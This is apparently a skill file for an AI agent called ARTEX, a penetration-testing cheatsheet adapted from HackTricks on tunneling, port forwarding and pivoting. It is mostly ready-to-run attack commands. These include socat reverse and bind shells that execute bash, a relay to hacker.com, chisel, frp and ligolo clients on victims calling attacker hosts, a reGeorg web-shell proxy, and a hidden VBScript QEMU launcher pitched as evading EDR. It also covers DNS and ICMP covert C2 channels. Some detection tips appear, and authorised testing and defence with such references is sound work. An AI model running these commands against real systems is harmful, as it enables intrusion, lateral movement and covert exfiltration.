---
name: tunneling-port-forwarding
description: Tunneling and port forwarding cheatsheet — SSH tunnels, chisel, socat, ligolo-ng, proxychains, plink, netsh portproxy, and pivot techniques for penetration testing and bug bounty.
trigger: tunneling, port forwarding, ssh tunnel, chisel, proxychains, ligolo, socat tunnel, plink, netsh portproxy, pivoting, port pivot, socks proxy, dynamic port forwarding, reverse tunnel
---

# Tunneling & Port Forwarding

Source: https://hacktricks.wiki/

## ARTEX environment fit

`ssh`/`nc`/`socat` are not confirmed pre-installed in ARTEX's container (only `netcat-openbsd` is — `nc`
should work; `socat` is not in the Dockerfile's package list, confirm before relying on it). Go-based
binaries (chisel, ligolo-ng) and `frp`/`cloudflared`/`ngrok` are not pre-installed but are fetchable at
runtime via `curl`/`wget` where the engagement's egress allowlist permits. Windows-specific sections
(`netsh portproxy`, `plink.exe`, `SocksOverRDP`) describe commands to run **on an already-reached Windows
target**, not inside ARTEX itself. Meterpreter/Cobalt Strike sections describe C2-framework-specific
pivoting and require that framework actually being in use on the engagement — not assumed present here.

## Nmap Tip

**ICMP** and **SYN** scans cannot be tunnelled through socks proxies. Always disable ping discovery (`-Pn`) and specify TCP scans (`-sT`) when scanning through a tunnel.

---

## Bash Relay (No Tools)

**Host -> Jump -> InternalA -> InternalB**

```bash
# On the jump server: bridge port 3333 to 5985
mknod backpipe p
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA (accessible from Jump, can reach InternalB)
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From attacker host via Jump
evil-winrm -u username -i Jump
```

---

## SSH

### X11 Forwarding

```bash
ssh -Y -C <user>@<ip>   # -Y less secure but faster than -X
```

### Local Port Forwarding (Port2Port)

Forward a remote/local port through an SSH hop to reach a third host:

```bash
# Expose local port 1521 on the SSH server as port 10521
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1

# Expose a remote host's port 1521 via the SSH server
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1

# Forward attacker_port through compromised SSH host to victim
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]
# Example:
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### Dynamic Port Forwarding / SOCKS Proxy

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised>
# All traffic sent to attacker_port exits through the compromised server
# Use with proxychains
```

### Reverse Port Forwarding

Useful to catch reverse shells from internal hosts through a DMZ:

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Send reverse shell to dmz_internal_ip:443 — captured on localhost:7000

# Required on Ubuntu targets — edit /etc/ssh/sshd_config:
# GatewayPorts yes
```

### VPN Tunnel over SSH

Requires root on both ends and sshd configured with:
```
PermitRootLogin yes
PermitTunnel yes
```

```bash
ssh root@server -w any:any          # Creates tun interfaces on both sides

# Client side
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0
ip link set tun0 up

# Server side
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0
ip link set tun0 up

# Enable forwarding on server
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE

# Add route on client
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> **Security — Terrapin Attack (CVE-2023-48795):** The 2023 downgrade attack lets a MitM tamper with the SSH handshake and inject data into forwarded channels (`-L`, `-R`, `-D`). Patch to OpenSSH >= 9.6 / LibreSSH >= 6.7 or disable `chacha20-poly1305@openssh.com` and `*-etm@openssh.com` in sshd_config/ssh_config.

---

## sshuttle

Tunnel all traffic to a subnet transparently through SSH:

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24

# With private key, daemon mode
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
```

---

## Proxychains

Configure after setting up a SOCKS proxy (chisel, SSH `-D`, Meterpreter, etc.):

```bash
# /etc/proxychains.conf
socks4 127.0.0.1 1080
# or
socks5 127.0.0.1 1080

# Use with any tool
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25

# Change default DNS (4.2.2.2) — edit /usr/lib/proxychains3/proxyresolv
# On Windows: set IP of the domain controller
```

---

## Chisel

Download from: https://github.com/jpillora/chisel/releases

**Must use the same version for client and server.**

### SOCKS Proxy

```bash
# Attacker (server)
./chisel server -p 8080 --reverse

# Victim (client) — creates SOCKS5 proxy on attacker:1080
./chisel-x64.exe client 10.10.14.3:8080 R:socks

# Alternative: victim is server (port 8080 exposed)
./chisel server -v -p 8080 --socks5
# Attacker connects as client
./chisel client -v 10.10.10.10:8080 socks
```

### Port Forwarding

```bash
# Attacker (server)
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse

# Victim (client) — forward victim's 127.0.0.1:4505 to attacker:4505
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505
```

---

## Ligolo-ng

Download from: https://github.com/nicocha30/ligolo-ng

**Use the same version for agent and proxy.**

### Basic Tunnel Setup

```bash
# 1. Start proxy on attacker (auto-generates self-signed TLS certs)
sudo ./proxy -selfcert

# 2. Create tunnel interface
interface_create --name "ligolo"

# 3. Get certificate fingerprint for agent validation
certificate_fingerprint

# 4. Run agent on victim
./agent -connect <proxy_ip>:11601 -v -accept-fingerprint <fingerprint>

# 5. Select session on proxy
session
1

# 6. Start tunnel
tunnel_start --tun "ligolo"

# 7. View agent network config
ifconfig

# 8. Add route to agent's network
interface_add_route --name "ligolo" --route <network_address>/<netmask>

# 9. View interfaces
interface_list
```

### Listener (Agent Binding)

```bash
# Forward agent port 30000 to proxy port 10000
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp

# List listeners
listener_list
```

### Access Agent's Local Services

```bash
# Route 240.0.0.1 through ligolo interface to reach agent's loopback
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

---

## Socat

Static binaries: https://github.com/andrew-d/static-binaries

### Bind Shell

```bash
victim>   socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### Reverse Shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim>   socat TCP4:<attacker_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port Forwarding

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### Port Forwarding Through SOCKS

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### Meterpreter via SSL

```bash
# Attacker: relay SSL:443 → meterpreter on 3333
socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333

# Victim
socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5

# Bypass non-authenticated proxy on victim
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

### SSL Socat Tunnel (/bin/sh Console)

```bash
# Generate certs on BOTH sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt > $FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem

# Attacker listener
socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh

# Victim connects
socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### Remote Port2Port (SSH Relay via Socat)

```bash
# Attacker: redirect port 443 → local 2222
sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr

# Victim: loop connecting to attacker:443, forward to local SSH:22
while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22; done

# Attacker: SSH into victim via port 2222
ssh localhost -p 2222 -l www-data -i vulnerable
```

---

## Plink.exe (Windows)

Console PuTTY — creates reverse SSH tunnels from Windows victims. Requires SSH service open on attacker.

```bash
# Syntax
echo y | plink.exe -l <username> -pw <password> [-p <port>] -R <attacker_port>:<next_ip>:<final_port> <attacker_ip>

# Example: forward victim's local 9090 to attacker's 9090
echo y | plink.exe -l root -pw password -R 9090:127.0.0.1:9090 10.11.0.41
```

---

## Windows netsh portproxy

Requires local admin. IPv4-to-IPv4 TCP relay built into Windows.

```bash
# Add rule
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444

# List rules
netsh interface portproxy show v4tov4

# Delete rule
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

---

## Meterpreter Pivoting

### Port Forwarding

```bash
# Inside meterpreter session
portfwd add -l <attacker_port> -p <remote_port> -r <remote_host>
```

### SOCKS Proxy via Route

```bash
background
route add <IP_victim> <Netmask> <Session>   # e.g. route add 10.10.10.14 255.255.255.0 8
use auxiliary/server/socks_proxy
run   # default port 1080
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf
```

### autoroute + SOCKS

```bash
background
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET 10.1.13.0
set NETMASK 255.255.255.0
run
use auxiliary/server/socks_proxy
set VERSION 4a
run
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf
```

---

## Cobalt Strike

### SOCKS Proxy

```bash
beacon> socks 1080
# Configure proxychains with port 1080
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### Reverse Port Forward (rPortFwd)

Port opens on beacon host; traffic sent to Team Server then forwarded onward.

```bash
rportfwd [bind_port] [forward_host] [forward_port]
rportfwd stop [bind_port]
```

### rPortFwd Local (rPortFwd_local)

Port opens on beacon host; traffic sent to Cobalt Strike **client** (not Team Server).

```bash
rportfwd_local [bind_port] [forward_host] [forward_port]
rportfwd_local stop [bind_port]
```

Notes:
- Traffic tunnels within Beacon's C2 traffic (P2P links included).
- No admin required for high ports.

---

## rpivot

Repo: https://github.com/klsecservices/rpivot

Reverse tunnel creating a SOCKS4 proxy on 127.0.0.1:1080.

```bash
# Attacker
python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080

# Victim
python client.py --server-ip <rpivot_server_ip> --server-port 9999

# Through NTLM proxy (password)
python client.py --server-ip <rpivot_server_ip> --server-port 9999 \
  --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 \
  --domain CONTOSO.COM --username Alice --password P@ssw0rd

# Through NTLM proxy (hash)
python client.py --server-ip <rpivot_server_ip> --server-port 9999 \
  --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 \
  --domain CONTOSO.COM --username Alice \
  --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

---

## reGeorg

Repo: https://github.com/sensepost/reGeorg

Upload a web shell (ashx/aspx/js/jsp/php) and proxy through it:

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

---

## SocksOverRDP + Proxifier

Requires RDP access to target.

1. Download [SocksOverRDP x64 Binaries](https://github.com/nccgroup/SocksOverRDP/releases) and [Proxifier Portable](https://www.proxifier.com/download/#win-tab).

```bash
# Attacker: register the DVC plugin
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

2. Connect via RDP (`mstsc.exe`) — plugin auto-activates and listens on 127.0.0.1:1080.
3. On victim, upload and run `SocksOverRDP-Server.exe`.
4. Confirm port 1080 listening on attacker: `netstat -antb | findstr 1080`.
5. Configure Proxifier: Profile -> Proxy Servers (SOCKS 127.0.0.1:1080) + Proxification Rules.

---

## FRP (Fast Reverse Proxy)

Repo: https://github.com/fatedier/frp

Supports TCP, UDP, HTTP/S, SOCKS, and P2P NAT hole-punching. v0.53.0+ supports SSH Tunnel Gateway mode.

### Classic Reverse TCP Tunnel

```toml
# frpc.toml (victim)
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

```bash
# Attacker
./frps -c frps.toml      # listens 0.0.0.0:7000

# Victim
./frpc -c frpc.toml      # exposes victim:3389 as frps:5000
```

### SSH Gateway Mode (No frpc Binary on Victim)

```toml
# frps.toml — add this line
sshTunnelGateway.bindPort = 2200
```

```bash
# Victim — uses stock OpenSSH
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
# Publishes victim:8080 as attacker_ip:9000 — no extra binary needed
```

---

## NTLM Proxy Bypass

### OpenVPN

```
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm
```

### Cntlm

http://cntlm.sourceforge.net/

```ini
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Bind local port 2222 through NTLM proxy to attacker:443. Connect SSH or Meterpreter to localhost:2222.

---

## Cloudflared (Cloudflare Tunnel)

Creates outbound HTTPS-only tunnels — no inbound firewall rules needed.

```bash
# Quick expose — generates https://<random>.trycloudflare.com
cloudflared tunnel --url http://localhost:8080

# SOCKS5 pivot
cloudflared tunnel --url socks5://localhost:1080 --socks5
# Configure proxychains to 127.0.0.1:1080

# Persistent named tunnel
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
cloudflared tunnel run mytunnel
```

All traffic leaves outbound over port 443 — bypasses ingress ACLs and NAT. Run with `--user` flag or in containers when possible.

---

## ngrok

Expose local services to the internet in one command.

```bash
# Install and configure
tar xvzf ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
./ngrok config edit   # paste your authtoken

# TCP tunnel (reverse shell catcher)
./ngrok tcp 4444
# Connect: nc $(dig +short 0.tcp.ngrok.io) <assigned_port>

# HTTP service
./ngrok http localhost:8080 --host-header=rewrite

# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"

# Expose files
./ngrok http file:///tmp/httpbin/
```

### ngrok.yaml Multi-Tunnel Config

```yaml
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

---

## DNS Tunneling

### Iodine

https://code.kryo.se/iodine/ — Requires root on both ends; creates tun adapters.

```bash
# Server (attacker)
iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com

# Client (victim)
iodine -f -P P@ssw0rd tunneldomain.com -r
# Victim appears at 1.1.1.2

# SSH over the DNS tunnel (slow — use compression)
ssh user@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

Repo: https://github.com/iagox86/dnscat2 — No root required; C2 over DNS.

```bash
# Attacker
ruby ./dnscat2.rb tunneldomain.com

# Victim
./dnscat2 tunneldomain.com

# Internal network / CTF
ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
./dnscat2 --dns host=10.10.10.10,port=5353
```

#### PowerShell Client

```powershell
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### Port Forwarding via dnscat

```bash
session -i <session_id>
listen [lhost:]lport rhost:rport
# Example: listen 127.0.0.1:8080 10.0.0.20:80
```

---

## ICMP Tunneling

### Hans

https://github.com/friedrich/hans — Requires root; tun adapters over ICMP echo.

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd   # server (attacker)
./hans -f -c <server_ip> -p P@ssw0rd -v  # client (victim)
ping 1.1.1.100   # victim appears here after connect
```

### ptunnel-ng

Repo: https://github.com/utoni/ptunnel-ng

```bash
sudo ./autogen.sh   # build

# Victim (server — needs to receive ICMP)
sudo ptunnel-ng

# Attacker (client)
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>

# SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1

# SOCKS proxy through SSH over ICMP
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

---

## Covert VM Tunnels via QEMU

Abuse QEMU `hostfwd` to create a disposable SSH jump box inside an ephemeral VM. No drivers or admin rights required — portable binaries only.

```powershell
# Windows victim
qemu-system-x86_64.exe `
  -m 256M `
  -drive file=tc.qcow2,if=ide `
  -netdev user,id=n0,hostfwd=tcp::2222-:22 `
  -device e1000,netdev=n0 `
  -nographic
```

```vb
' Hidden launch via VBScript (update.vbs)
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Why it evades EDR: host sees only benign loopback traffic; malicious process lives inside a separate OS; no kernel drivers installed.

**Detection:** Alert on QEMU/VirtualBox binaries in user-writable paths; block outbound connections from `qemu-system*.exe`; hunt for unusual listening ports (2222, 10022) after QEMU launch.

---

## AK47C2 — DNS + HTTP Dual-Channel C2 (Storm-2603)

Covert C2 using only outbound DNS TXT queries and plain HTTP POST — rarely blocked on corporate networks.

**DNS mode:** Generates random 5-char SessionID; XOR-encrypts with ASCII key `VHBD@H`; hex-encodes; builds labels under 63 bytes; queries TXT/MG records for `update.updatemicfosoft.com`.

**HTTP mode:** JSON envelope `{"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}` XOR-encrypted same key, sent as `POST /` with `Content-Type: text/plain`.

**Blue Team detection:**
- Flag long hex labels in DNS TXT queries ending in rare domains.
- YARA: `6?56484244?484` (VHBD@H XOR key in hex).
- Flag text/plain POST bodies that are pure hex and even-length.

---

## IIS / HTTP.sys Relay (ShadowPad / Ink Dragon)

Turns compromised IIS servers into dual-purpose backdoor + relay by calling `HttpAddUrl` to intercept matching requests at the HTTP.sys layer before IIS sees them.

Key details:
- Wildcard URL prefix matching via semicolon-separated list.
- First 2 bytes of request body seed a 32-bit PRNG; remaining bytes XOR-decrypted per-packet.
- Relay: pairs "server" upstream nodes with "client" downstream implants; pipes bytes until one side closes; entries pruned after ~30s without heartbeat.
- Logs source IP, destination IP, bytes forwarded for each pairing.

---

## Other Tunneling Tools

| Tool | Use Case |
|------|----------|
| [SSF](https://github.com/securesocketfunneling/ssf) | Encrypted multi-protocol tunnel framework |
| [3proxy](https://github.com/z3APA3A/3proxy) | Tiny proxy server (SOCKS, HTTP, TCP pipe) |
| [gtunnel](https://github.com/hotnops/gtunnel) | Go-based tunnel |
| [YARP](https://github.com/microsoft/reverse-proxy) | Microsoft's reverse proxy |

---

## Quick Reference: Tool Selection

| Scenario | Best Tool |
|----------|-----------|
| Linux pivot host, no firewall | SSH `-L` / `-D` / `-R` |
| Windows victim, need SOCKS | chisel R:socks |
| Full network pivot, multiple hops | ligolo-ng |
| Quick port relay, no install | socat or netsh portproxy |
| Windows → attacker reverse tunnel | plink.exe -R |
| Bypass NTLM proxy | rpivot or cntlm |
| Egress HTTPS only | cloudflared or ngrok |
| Fully covert DNS/ICMP only | iodine or dnscat2 |
| RDP access available | SocksOverRDP + Proxifier |
| Post-exploitation framework | Meterpreter portfwd/socks or CS socks |

---

## References

- https://hacktricks.wiki/generic-methodologies-and-resources/tunneling-and-port-forwarding
- [TrustedSec — Covert Tunnels via QEMU Virtualization](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [Check Point — Storm-2603 AK47C2](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [Check Point — Ink Dragon ShadowPad Relay](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
